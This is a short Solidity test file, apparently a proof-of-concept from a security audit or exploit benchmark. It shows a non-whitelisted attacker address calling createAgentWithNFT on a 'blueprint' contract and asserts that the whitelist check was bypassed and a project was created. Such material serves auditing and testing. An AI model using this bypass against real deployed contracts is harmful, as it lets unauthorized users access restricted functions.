// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xB0B);
        uint256 tokenId = 4242;
        bytes32 pid = keccak256("whitelist-bypass-project");

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            pid,
            "base64Proposal",
            dummyAddress,
            "https://app.crestal.network",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "whitelist bypass failed");

        // Forbidden effect: non-whitelisted attacker created an agent/project.
        blueprint.getProjectInfo(pid);
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "NFT not marked Pickup");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
    }
}
